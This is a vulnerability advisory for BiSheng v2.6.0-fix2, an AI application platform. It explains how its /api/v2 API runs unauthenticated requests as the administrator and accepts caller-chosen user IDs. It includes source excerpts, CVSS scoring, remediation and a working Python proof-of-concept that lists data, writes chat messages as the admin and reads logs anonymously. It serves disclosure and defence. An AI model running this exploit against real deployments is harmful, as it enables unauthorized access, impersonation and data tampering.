# BiSheng v2.6.0-fix2 missing authentication on /api/v2 executes requests as root (CWE-306, CVSS 9.1)

## Summary

BiSheng v2.6.0-fix2 exposes the entire /api/v2 OpenAPI surface without authentication: the router is mounted with no authentication dependency, and 41 of its 44 routes never read the enable_guest_access setting. By default, requests execute as the server-configured default operator (user 1, the initial administrator), so an anonymous caller can list, create, rename, and delete knowledge bases; upload, list, and delete files; retrieve document chunks; and read application logs. The caller can also supply an arbitrary user_id to act as another user; the v1 API returns 401 for equivalent unauthenticated requests, confirming that v2 is an unauthenticated bypass rather than a global anonymous mode.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: v2.6.0-fix2 (verified on v2.6.0-fix2, the latest 2.6.x GitHub Release, commit 09b9b4d8, released 2026-08-11; earlier 2.x versions were not dynamically tested)
Component: OpenAPI v2 router and its filelib / chat / knowledge / llm / citation / workflow endpoints
CWE: CWE-306 (primary), CWE-639

ROOT CAUSE

The v2 router is mounted with no authentication dependency:

    src/backend/bisheng/api/router.py:94
      router_rpc = APIRouter(prefix='/api/v2', )

    src/backend/bisheng/main.py:143-144
      app.include_router(router)
      app.include_router(router_rpc)

Eight sub-routers are included under router_rpc (knowledge, filelib, chat, assistant, workflow, llm, flow, citation) and none of the include_router calls adds a dependency. Runtime introspection on 2026-11-19 enumerated 44 routes under /api/v2 with 0 route-level authentication dependencies.

Identity is substituted from the server configuration:

    src/backend/bisheng/open_endpoints/domain/utils.py:36-40
      user_id = settings.get_from_db('default_operator').get('user')
      if not user_id:
          raise HTTPException(status_code=500, detail='Not configureddefault_operatorIIuserConfigure')
      # Find default user information
      login_user = UserDao.get_user(user_id)

The shipped default_operator configuration sets user: 1 and enable_guest_access: true (src/backend/bisheng/initdb_config.yaml:37-38). User 1 is the initial administrator: AdminRole is 1 (src/backend/bisheng/database/constants.py:6); when settings.admin is configured, the initial data creates user_id=1 with the admin role (src/backend/bisheng/common/init_data.py:104-123); the first registrant is forced to user_id=1 with AdminRole (src/backend/bisheng/user/domain/services/user.py:274-287). The userrole row (user_id=1, role_id=1) maps to the System Admin role, and AdminRole = 1 makes is_admin() true.

The caller can also choose the acting identity:

    src/backend/bisheng/open_endpoints/domain/utils.py:77-104
      async def resolve_operator(user_id: int | None = None) -> UserPayload:
          ...
          if user_id is None:
              return await get_default_operator_async()
          target_user = await UserDao.aget_user(user_id)
          ...

The filelib list, file list, and retrieve endpoints pass a caller-supplied user_id into resolve_operator:

    src/backend/bisheng/open_endpoints/api/endpoints/filelib.py:154-173
      @router.get('/', status_code=200)
      async def get_knowledge(
              *,
              request: Request,
              knowledge_type: int = Query(default=KnowledgeTypeEnum.NORMAL.value, alias='type'),
              ...
              user_id: int | None = None,
              ...
      ):
          ...
          login_user = await resolve_operator(user_id)

The chat sync endpoint takes the user_id directly from the request body and falls back to the default operator:

    src/backend/bisheng/open_endpoints/api/endpoints/chat.py:80-102
      @router.post('/sync/messages', status_code=200)
      def sync_message(*,
                       flow_id: UUID = Body(embed=True),
                       chat_id: str = Body(embed=True),
                       message_list: List[SyncMessage] = Body(embed=True),
                       user_id: int = Body(default=None, embed=True)):
          flow_id = flow_id.hex
          user_id = user_id if user_id else settings.get_from_db('default_operator').get('user')

          batch_message = [
              ChatMessage(is_bot=message.is_send,
                          source=0,
                          message=message.message,
                          extra=json.dumps(message.extra),
                          type='answer',
                          category='answer',
                          flow_id=flow_id,
                          user_id=user_id,
                          chat_id=chat_id,
                          create_time=message.create_time) for message in message_list
          ]
          ChatMessageDao.insert_batch(batch_message)
          return resp_200()

The filelib surface also exposes knowledge-base CRUD, file upload/delete/list, chunk retrieval, QA CRUD, and an application-log reader:

    src/backend/bisheng/open_endpoints/api/endpoints/filelib.py:493-503
      @router.get('/download_statistic')
      def download_statistic_file(file_path: str):
          suffix = file_path.split('.')[-1]
          if suffix != 'log':
              raise ServerError.http_exception(msg='only .log file supported download')
          dir_path = file_path.replace('.log', '')
          if dir_path.find(".") != -1 or not dir_path.startswith("/app/data"):
              raise ServerError.http_exception(msg='invalid file path, file path must not contain .')
          file_name = os.path.basename(file_path)
          return FileResponse(file_path, filename=file_name)

The enable_guest_access setting is read in only three places in the backend: flow.py:21, assistant.py:267, and assistant.py:287. The filelib, chat, knowledge, llm, citation, and workflow routers do not read it.

WHY THIS IS A VULNERABILITY

We tested and rejected the following alternative explanations:

- "The v2 plane is an internal integration surface." The shipped compose publishes the backend on 7860 (docker/docker-compose.yml:85-86) and the frontend on 3001 (:160-161); the nginx configuration proxies /api to backend:7860 (docker/nginx/conf.d/default.conf:50-52; websocket.conf:18-19). The shipped compose configures no network allowlist, API key, or request signature on router_rpc; an operator-side firewall is outside the compose file. The design assumption in the endpoint docstrings (external systems do not need user JWTs) is not a security control.
- "enable_guest_access is the anonymous-access switch." Only 3 of the 44 routes read it; 41 never do. This was verified dynamically: with enable_guest_access=false, GET /api/v2/flows/{id} returned a business status_code 403 in an HTTP 200 envelope, while GET /api/v2/filelib/ still returned 200.
- "The default operator is a restricted service account." It is user 1, the System Admin (the userrole row user_id=1, role_id=1); anonymous actions execute with that role. Audited knowledge-base operations (for example, create and delete) are recorded as operator 1; the chat sync write is attributed to user_id=1 in the chatmessage row and does not create an auditlog row.
- "The v2 API ignores credentials, so this is a global anonymous mode." The v1 API returns 401 for equivalent unauthenticated requests, and v2 returns 200 even with an invalid Bearer token. The behavior is a v2-specific bypass, not a deployment-wide anonymous mode.
- "user_id is only a filter." resolve_operator(user_id) and the chat sync body accept any user_id without checking it against the caller. A request with user_id=1 returns the default operator's visible resources; user_id=999 returns a business 404/empty result, which is itself an existence oracle. The resolved identity then runs the normal per-user visibility checks (resolve_operator builds a UserPayload via init_login_user, src/backend/bisheng/open_endpoints/domain/utils.py:77-104; src/backend/bisheng/user/domain/services/auth.py:550-555), so the caller can read exactly what that user can read; the defect is that the caller chooses the identity without authentication.
- "Knowledge-base creation requires an embedding model." In a deployment with no embedding model, anonymous POST /api/v2/filelib/ returns business 10901; that is an environment precondition, not an authentication control. After a real embedding model was registered, the full anonymous chain (create, rename, upload, parse, embed, retrieve, delete, log read) completed; the minimal PoC below avoids KB creation and uses the read/log/chat paths that need no model.

## Proof of Concept

Preconditions:
  - A network-reachable BiSheng deployment; the shipped compose publishes the backend on 7860 (docker/docker-compose.yml:85-86) and the frontend on 3001 (:160-161).
  - The deployment is initialized and user 1 (the initial administrator) exists; on a pristine instance with no users, get_default_operator returns 500 instead of the expected 200.
  - No account, cookie, or Authorization header is required for the v2 cases.
  - The application log path /app/data/bisheng.log exists (the default deployment writes it; docker/bisheng/config/config.yaml:135, mounted at docker/docker-compose.yml:102-104).
  - The full KB create/upload/retrieve chain needs an embedding model; this minimal PoC avoids KB creation and uses the list/log/chat paths.
  - Tested on v2.6.0-fix2 (commit 09b9b4d8); the shipped compose's default backend image tag is v2.6.0-fix, so pin or override the image to dataelement/bisheng-backend:v2.6.0-fix2 before reproducing.

Setup:
    export BISHENG_BASE=http://127.0.0.1:7860
    (Windows: use set BISHENG_BASE=http://127.0.0.1:7860 in cmd, or $env:BISHENG_BASE="http://127.0.0.1:7860" in PowerShell; the script defaults to http://127.0.0.1:7860, so this can be omitted locally.)

Save the following as poc_bisheng_v2_noauth.py, then run:
    python3 poc_bisheng_v2_noauth.py

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 missing authentication on /api/v2 executes requests as root (CWE-306, CVSS 9.1)
# Dynamically verified 2026-11-19 against BiSheng v2.6.0-fix2.

import json
import os
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
MARKER = "BISHENG_MARKER_" + secrets.token_hex(4)
FLOW_ID = secrets.token_hex(16)
NOW = "2026-01-01 00:00:00"

def request(method, path, body=None, extra_headers=None):
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(BASE + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    for key, value in (extra_headers or {}).items():
        req.add_header(key, value)
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except urllib.error.URLError as exc:
        return -1, repr(exc).encode()

def envelope(raw):
    try:
        parsed = json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return None, None
    return parsed.get("status_code"), parsed.get("data")

def show(label, status, raw, limit=300):
    code, data = envelope(raw)
    text = raw.decode("utf-8", "replace")
    print("[*] %s: HTTP %s status_code %s" % (label, status, code))
    print("    " + text[:limit].replace("\n", " "))

#Case A: anonymous v2 list
status, raw = request("GET", "/api/v2/filelib/?type=1")
show("A anonymous v2 list", status, raw)

#Case B: v1 control must require authentication
status, raw = request("GET", "/api/v1/user/info")
show("B v1 control", status, raw)

#Case C: anonymous chat message write as the default operator
payload = {
    "flow_id": FLOW_ID,
    "chat_id": MARKER,
    "message_list": [
        {"is_send": False, "message": MARKER, "create_time": NOW, "extra": {}}
    ],
}
status, raw = request("POST", "/api/v2/chat/sync/messages", payload)
show("C anonymous chat write", status, raw)
print("    SQL check: SELECT id,user_id,tenant_id,chat_id,message FROM bisheng.chatmessage WHERE chat_id='%s';" % MARKER)
print("    Cleanup: DELETE FROM bisheng.chatmessage WHERE chat_id='%s';" % MARKER)

#Case D: anonymous application log read
query = urllib.parse.urlencode({"file_path": "/app/data/bisheng.log"})
status, raw = request("GET", "/api/v2/filelib/download_statistic?" + query)
print("[*] D anonymous log read: HTTP %s bytes %s" % (status, len(raw)))
#Log content is intentionally not printed; the byte count proves the read.

#Case E: caller-supplied user_id
for uid in ("1", "999"):
    status, raw = request("GET", "/api/v2/filelib/?type=1&user_id=" + uid)
    show("E anonymous list user_id=%s" % uid, status, raw)

#Case F: v2 ignores an invalid bearer token
status, raw = request("GET", "/api/v2/filelib/?type=1",
                      extra_headers={"Authorization": "Bearer this.is.not.a.valid.token"})
show("F invalid bearer", status, raw)
```

Expected result:
  - A returns HTTP 200 with a list envelope (status_code 200).
  - B returns HTTP 401; the v1 API requires authentication.
  - C returns HTTP 200 and creates a chatmessage row with user_id=1, tenant_id=1, chat_id=BISHENG_MARKER_<tag> (operator SQL check).
  - D returns HTTP 200 and a non-empty application log (587,062 bytes in our 2026-11-19 run; the size varies with deployment uptime).
  - E returns 200 for user_id=1; user_id=999 returns a business 404/empty result, showing that the caller controls the identity used for the query.
  - F returns 200 even with an invalid Bearer token; v2 ignores credentials.
  - The 2026-11-19 verification comprised 6 cases plus 11 completion cases (anonymous KB create/rename/delete, file upload/parse/embed/retrieve, user_id impersonation, log read) and an independent adversarial rerun; the full KB chain required a registered embedding model, while this minimal PoC does not.

## Impact

Vulnerability class: missing authentication for a critical function (CWE-306) and authorization bypass through a user-controlled key (CWE-639) across the /api/v2 OpenAPI surface.

Who is affected: deployments that expose the /api/v2 router and use the shipped default_operator configuration (user 1, the initial administrator; src/backend/bisheng/initdb_config.yaml:37-38). The v2 router has no authentication dependency and 41 of its 44 routes never read the enable_guest_access setting, so the exposure applies to default deployments, not only to operators who enabled guest access.

Attacker capabilities:
  - List and read knowledge bases, files, document chunks, QA entries, and application logs across the default operator's tenant.
  - Create, rename, clear, and delete knowledge bases; upload, list, and delete files; trigger embedding and retrieval; poison RAG content.
  - Supply an arbitrary user_id to list, list files, or retrieve as that user.
  - Write chat messages as user 1 through /api/v2/chat/sync/messages; the chatmessage row is attributed to user_id=1 (chat sync does not write an audit log row).
  - Use an invalid Bearer token and still receive 200 from v2; the API ignores credentials entirely.

CVSS 3.1: 9.1 (Critical) - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N
  AV:N  the v2 router is reachable over the network (shipped compose 7860:7860 at docker/docker-compose.yml:85-86; frontend 3001 at :160-161; nginx /api proxy at default.conf:50-52)
  AC:L  the endpoints are open and enumerable; no special conditions
  PR:N  no credentials are required; invalid Bearer tokens are ignored
  UI:N  no other user interaction is required
  S:U   the API and the tenant data are in the same deployment security scope
  C:H   read tenant data (knowledge bases, files, chunks) and the application log
  I:H   create/modify/delete knowledge bases; create/delete files; write chat messages; poison RAG content
  A:N   the attack does not stop the service; data deletion is an integrity impact

Alternative scoring:
  - If data deletion is treated as an availability impact, A:L gives CVSS 3.1 9.4 (Critical) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L).
  - If the v2 API is treated as a separate security scope from the tenant data, S:C gives CVSS 3.1 10.0 (Critical) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N).
  - If a target-specific knowledge-base or user id is treated as a secret,
    AC:H gives CVSS 3.1 7.4 (High)
    (CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N); the open list endpoint
    makes AC:L the primary.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None identified within the tested 2.6.x scope; v3.0.x was not tested for this issue. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

## Severity

| Field | Value |
|------|------|
| **Severity** | `Critical` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` |
| **Score** | `9.1` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1-(1-0.56)(1-0.56)(1-0.00) = 0.806400; Impact (S:U) = 6.42 x 0.806400 = 5.177088; Exploitability = 8.22 x 0.85 x 0.77 x 0.85 x 0.85 = 3.887043; Base = roundup(5.177088 + 3.887043) = 9.1.

## Remediation

1. Add a global authentication dependency to router_rpc (API key, signed request, or a real principal) and enforce the guest-access policy consistently on every v2 endpoint.
2. Replace the configured default operator with a real authenticated principal; never execute anonymous requests as user 1.
3. Validate any caller-supplied user_id against the authenticated caller and reject cross-user requests.
4. Add object-level authorization to filelib, chat, knowledge, and citation operations, and record the real caller in the audit log.
5. Restrict the /api/v2 surface at the gateway or network layer until the authentication dependency is in place.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-306 | Missing Authentication for Critical Function | Primary weakness: the root cause described in Details. |
| 2 | CWE-639 | Authorization Bypass Through User-Controlled Key | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-19 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-23 | Reported privately to the vendor (GitHub Security Advisory GHSA-64rc-gw9j-c64p) |
| 2026-12-08 | This advisory published (vendor's 10-business-day response window expired 2026-12-07 with no response) |
| 2026-12-10 | Reported to the vendor (public GitHub issue [#2942](https://github.com/dataelement/bisheng/issues/2942)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
